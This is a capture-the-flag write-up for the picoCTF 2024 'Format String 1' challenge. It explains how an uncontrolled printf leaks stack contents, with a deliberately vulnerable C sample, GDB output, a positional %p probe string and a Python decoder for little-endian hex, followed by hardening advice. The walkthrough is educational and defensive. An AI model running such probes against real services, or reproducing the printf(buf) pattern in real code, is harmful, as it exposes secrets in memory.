---
title: "picoCTF 2024 — Format String 1"
description: "Educational binary analysis walkthrough for picoCTF 2024 Format String 1: inspecting 64-bit stack arguments via format specifiers and decoding little-endian hex strings."
pubDate: "2025-10-04"
slug: "picoctf-2024-format-string-1"
category: "Pwn"
series: "picoctf"
seriesOrder: 5
difficulty: "Intermediate"
tags: ["picoctf", "pwn", "format-string", "gdb", "encoding", "x86-64"]
officialUrl: "https://play.picoctf.org/"
comments: true
readingTime: 5
---

# picoCTF 2024 — Format String 1

Halloo **SuiiKawaii** dessu!! Today we're inspecting **picoCTF 2024 — Format String 1**, a clean x86-64 binary analysis challenge that demonstrates why passing an untrusted string directly as the first argument to `printf` exposes stack memory. Even without corrupting control flow, a single misplaced format string lets an observer read local variables straight out of the caller's stack frame.

![Suisei Format String](/assets/images/picoctf/suisei-6.gif)

## Challenge Context

> *"Patrick and SpongeBob were really happy with those orders you made for them, but now they're curious about the secret menu."*

The challenge provides `format-string-1.c` alongside a 64-bit ELF binary. At startup, the program opens `flag.txt` and copies its contents into a stack-allocated character array inside `main()`. It then prompts for an order string, reads user input into a separate stack buffer, and passes that buffer directly to `printf(buf)` instead of supplying a fixed format specifier.

---

## Source Inspection & Calling Convention

To understand why `%p` leaks stack variables, we need to look at how `printf` resolves variadic arguments under the **System V AMD64 ABI** used on Linux:

1. **First argument (`RDI`)**: holds the format string pointer itself (`buf`).
2. **Arguments 2 through 6 (`RSI`, `RDX`, `RCX`, `R8`, `R9`)**: `printf` interprets the first five format specifiers as values sitting in these five integer registers.
3. **Argument 7 onward (`RSP`, `RSP+8`, ...)**: once the five register slots are consumed, every subsequent specifier walks sequentially up the 64-bit stack in 8-byte increments.

Look at the difference between the vulnerable call and the intended safe call in C:

```c
// Vulnerable: user-controlled input is parsed as format directives
char flag[64];
char order[1024];
fgets(order, sizeof(order), stdin);
printf(order); // Missing "%s" allows %p / %lx / %n specifiers

// Safe: format string is a compile-time literal
printf("%s", order);
```

Because `flag` is a local `char[64]` array in `main()`, its ASCII bytes sit directly on the stack at a predictable 8-byte aligned offset relative to `RSP` at the moment `printf` is called.

---

## Probing the Stack with Positional Specifiers

Before connecting to the challenge container, it helps to verify the stack layout locally in GDB using a dummy `flag.txt` file containing a test marker such as `picoCTF{lab_demo_example}`.

```bash
$ echo 'picoCTF{lab_demo_example}' > flag.txt
$ gdb -q ./format-string-1
(gdb) break printf
(gdb) run <<< '%1$p.%6$p.%14$p.%15$p'
Breakpoint 1, __printf (format=0x7fffffffdc20 "%1$p.%6$p.%14$p.%15$p")
(gdb) x/16gx $rsp
0x7fffffffdc18: 0x0000555555555320  0x7b4654436f636970
0x7fffffffdc28: 0x6f6d65645f62616c  0x656c706d6178655f
0x7fffffffdc38: 0x0000000000000a7d  0x00007fffffffdd50
```

Notice two crucial details in that memory dump:
- **Positional specifiers (`%N$p`)**: instead of printing dozens of `%p` tokens, POSIX `printf` supports `$` indexing. `%6$p` reads the first 8-byte value at the top of the stack (after the 5 register slots), and `%14$p` through `%18$p` jump straight to the stack region holding `flag`.
- **Little-endian byte ordering**: x86-64 stores the least significant byte at the lowest address. The string `"picoCTF{"` (`70 69 63 6f 43 54 46 7b`) therefore prints as `0x7b4654436f636970` when read as a single 64-bit integer.

Sending a short positional probe to the lab binary confirms the exact contiguous slots holding the ASCII string:

```text
Give me your order and I'll read it back to you:
%14$p.%15$p.%16$p.%17$p.%18$p
Here's your order:
0x7b4654436f636970.0x6f6d65645f62616c.0x656c706d6178655f.0x0000000000000a7d.0x7fffffffdd50
```

Slots `14` through `17` contain printable ASCII bytes (`0x20`–`0x7e`) plus the closing brace and newline (`0x7d`, `0x0a`), while slot `18` transitions back into a stack frame pointer (`0x7fffffff...`).

---

## Reconstructing Little-Endian Words in Python

Manually reversing hex pairs is error-prone—especially when a 64-bit word has leading null bytes omitted by `%p` or returns `(nil)` on an empty slot. Using Python's `int.to_bytes(..., "little")` handles padding and byte swapping cleanly in one step:

```python
def decode_le_slots(tokens: list[str]) -> str:
    """Decode 64-bit little-endian %p hex tokens into printable ASCII."""
    chunks: list[bytes] = []
    for raw in tokens:
        token = raw.strip()
        if not token or token == "(nil)":
            continue
        value = int(token, 16)
        chunks.append(value.to_bytes(8, byteorder="little"))
    # Split at the first NUL terminator so trailing stack garbage isn't printed
    joined = b"".join(chunks).split(b"\x00", 1)[0]
    return joined.decode("ascii", errors="replace")

lab_sample = [
    "0x7b4654436f636970",
    "0x6f6d65645f62616c",
    "0x656c706d6178655f",
    "0x0000000000000a7d",
]
print(decode_le_slots(lab_sample))
# Output: picoCTF{lab_demo_example}
```

If an instance shifts stack offsets by a slot due to environment variables or `argv` length differences, simply widen the probe window (for example `%12$p` through `%22$p`) and slice starting from the `0x7b4654436f636970` (`picoCTF{`) marker.

---

## Defensive Hardening & Compiler Guardrails

Format string bugs are completely preventable at both the source and build-pipeline layers:

- **Fixed format literals:** Always write `printf("%s", buf)`, `fputs(buf, stdout)`, or `puts(buf)` when printing dynamic strings. Never pass a non-constant `char *` as the format argument.
- **Compiler enforcement:** Compile C/C++ targets with `-Wall -Wformat=2 -Werror=format-security`. Modern GCC and Clang treat non-literal format strings as hard build failures when `-Werror=format-security` is active.
- **Runtime hardening (`_FORTIFY_SOURCE=2` / `3`):** Distributions built with `-D_FORTIFY_SOURCE=2` route `printf` through `__printf_chk`, which aborts the process if `%n` appears inside a writable format string—though note that read-only specifiers like `%p` and `%s` still require source-level remediation.
- **Avoid staging secrets on the stack:** Zero sensitive buffers (`explicit_bzero`) immediately after use rather than leaving long-lived secrets in `main()`'s stack frame.

---

## Wrap-Up

Understanding how variadic functions walk registers and stack slots makes Format String 1 click immediately—and explains why `-Werror=format-security` belongs in every C/C++ CI build!

Until next time — **Otsumachi!!** 💙☄️✨

![Cinema](/assets/images/advice/cinema.gif)
